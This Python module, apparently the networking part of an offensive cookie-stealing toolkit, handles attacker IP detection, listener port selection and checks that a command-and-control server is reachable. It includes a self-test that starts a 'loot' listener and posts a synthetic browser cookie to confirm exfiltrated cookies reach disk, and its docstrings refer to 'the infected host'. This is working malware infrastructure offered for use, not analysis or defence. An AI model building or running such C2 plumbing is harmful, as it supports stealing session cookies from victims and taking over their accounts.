"""auto/network.py — IP detection, port scanning, C2 reachability.

Extracted from auto.py to keep the orchestrator thin. All public names are
re-exported by auto.py so existing imports and tests keep working.
"""
import json
import os
import shutil
import socket
import subprocess
import sys
import tempfile
import time
import urllib.parse
import urllib.request

ROOT = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))


def detect_ip():
    """Detect attacker's local IP (not 127.0.0.1)."""
    try:
        s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        s.settimeout(2)
        s.connect(("8.8.8.8", 80))
        ip = s.getsockname()[0]
        s.close()
        if ip.startswith("0.") or ip.startswith("169.254."):
            return "127.0.0.1"
        return ip
    except Exception:
        try:
            return socket.gethostbyname(socket.gethostname())
        except Exception:
            return "127.0.0.1"


def _is_private_ip(ip):
    """Check if IP is a private/LAN address (RFC 1918)."""
    try:
        parts = [int(x) for x in ip.split(".")]
        if len(parts) != 4:
            return False
        a, b = parts[0], parts[1]
        if a == 10:
            return True
        if a == 172 and 16 <= b <= 31:
            return True
        if a == 192 and b == 168:
            return True
        return False
    except Exception:
        return False


def detect_public_ip(timeout=5):
    """Fetch the attacker's public IP via api.ipify.org. Returns string or None."""
    try:
        req = urllib.request.Request("https://api.ipify.org")
        resp = urllib.request.urlopen(req, timeout=timeout)
        ip = resp.read().decode("utf-8", "replace").strip()
        parts = ip.split(".")
        if len(parts) == 4 and all(p.isdigit() for p in parts):
            return ip
        return None
    except Exception:
        return None


def find_best_port(start=9400, end=9500, preferred=None):
    """Scan a range of ports and return the first one that is free."""
    if preferred:
        try:
            s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            s.bind(("0.0.0.0", preferred))
            s.close()
            return preferred
        except (OSError, socket.error):
            pass

    for p in range(start, end + 1):
        try:
            s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            s.bind(("0.0.0.0", p))
            s.close()
            return p
        except (OSError, socket.error):
            continue
    return None


def check_c2_reachable(c2_url, timeout=4):
    """Verify the C2 serves /health, not merely that a port accepts TCP.

    A local or LAN address is our own listen.py, so probe loopback: a TCP
    connect to the LAN IP can fail from the same host (NAT hairpin) even while
    the listener is healthy. A remote URL is probed over its real scheme, which
    is the path the infected host will take. Returns (ok, detail).
    """
    try:
        u = urllib.parse.urlparse(c2_url)
        host = u.hostname
        port = u.port or (443 if u.scheme == "https" else 80)
        if not host:
            return False, "no hostname in C2 URL"
        local = host.lower() in ("127.0.0.1", "localhost") or host == detect_ip()
        if local:
            try:
                req = urllib.request.Request("http://127.0.0.1:%d/health" % port)
                with urllib.request.urlopen(req, timeout=timeout) as resp:
                    if resp.status == 200:
                        return True, "local listener answers /health on %d" % port
                    return False, "/health returned HTTP %d" % resp.status
            except Exception:
                return False, "listener not started on port %d" % port
        target = "%s://%s%s/health" % (u.scheme or "http", u.netloc, u.path.rstrip("/"))
        req = urllib.request.Request(target)
        with urllib.request.urlopen(req, timeout=timeout) as resp:
            if resp.status == 200:
                return True, "%s answers /health" % host
            return False, "/health returned HTTP %d" % resp.status
    except Exception as ex:
        return False, str(ex)


def selftest_c2(port=None, timeout=8):
    """Prove the C2 pipeline end-to-end with a throwaway listener.

    Spawns listen.py on a free loopback port with a temporary loot dir, waits
    for /health, POSTs one synthetic cookie and checks it reached disk.
    Returns (ok, detail). Never touches the real loot directory.
    """
    if port is None:
        port = find_best_port(9411, 9450)
    if port is None:
        return False, "no free port in 9411-9450 for the selftest"

    work = tempfile.mkdtemp(prefix="ck_selftest_")
    log_path = os.path.join(work, "listener.log")
    log = open(log_path, "wb")
    proc = subprocess.Popen(
        [sys.executable, os.path.join(ROOT, "listen.py"), str(port),
         "--bind", "127.0.0.1", "--loot", work],
        stdout=log, stderr=subprocess.STDOUT, cwd=ROOT)
    base = "http://127.0.0.1:%d" % port
    ok, detail = False, ""
    try:
        deadline = time.time() + timeout
        while time.time() < deadline and proc.poll() is None:
            try:
                with urllib.request.urlopen(base + "/health", timeout=1) as r:
                    if r.status == 200:
                        break
            except Exception:
                time.sleep(0.15)
        else:
            detail = "listener did not answer /health"

        if not detail:
            body = json.dumps([{
                "browser": "selftest", "profile": "default",
                "domain": "selftest.invalid", "name": "ck_selftest",
                "value": "ok", "path": "/", "expirationDate": 0,
            }]).encode("utf-8")
            req = urllib.request.Request(
                base + "/", data=body, method="POST",
                headers={"Content-Type": "application/json",
                         "X-CookieLog-Host": "selftest"})
            with urllib.request.urlopen(req, timeout=4) as r:
                if r.status != 200:
                    detail = "POST returned HTTP %d" % r.status
            if not detail:
                rows = json.load(open(os.path.join(work, "all_cookies.json"), encoding="utf-8"))
                if any(c.get("name") == "ck_selftest" for c in rows):
                    ok, detail = True, "POST persisted 1 synthetic cookie"
                else:
                    detail = "POST accepted but no cookie on disk"
    except Exception as ex:
        detail = str(ex)
    finally:
        try:
            proc.terminate()
            proc.wait(timeout=5)
        except Exception:
            proc.kill()
        log.close()
        if not ok:
            try:
                with open(log_path, encoding="utf-8", errors="replace") as f:
                    tail = " | ".join(f.read().splitlines()[-3:])
                if tail:
                    detail = (detail + " -- " if detail else "") + tail
            except Exception:
                pass
        shutil.rmtree(work, ignore_errors=True)
    return ok, detail


def find_port_owner_pid(port):
    """Return (pid, cmdline) of whatever is LISTENing on port, or (None, None)."""
    import subprocess
    import re
    try:
        if __import__("sys").platform == "win32":
            out = subprocess.run(["netstat", "-ano", "-p", "tcp"],
                                  capture_output=True, text=True, timeout=10).stdout
            for line in out.splitlines():
                parts = line.split()
                if len(parts) >= 5 and parts[3].upper() == "LISTENING" and parts[1].endswith(":%d" % port):
                    pid = int(parts[4])
                    cl = subprocess.run(["powershell", "-NoProfile", "-Command",
                                          "(Get-CimInstance Win32_Process -Filter 'ProcessId=%d').CommandLine" % pid],
                                         capture_output=True, text=True, timeout=10)
                    return pid, (cl.stdout or "").strip()
        else:
            out = subprocess.run(["ss", "-ltnp"], capture_output=True, text=True, timeout=10).stdout
            for line in out.splitlines():
                if ":%d " % port not in line and not line.rstrip().endswith(":%d" % port):
                    continue
                m = re.search(r'pid=(\d+)', line)
                if not m:
                    continue
                pid = int(m.group(1))
                try:
                    with open("/proc/%d/cmdline" % pid, "rb") as f:
                        cl = f.read().replace(b"\x00", b" ").decode("utf-8", "replace").strip()
                except Exception:
                    cl = ""
                return pid, cl
    except Exception:
        pass
    return None, None
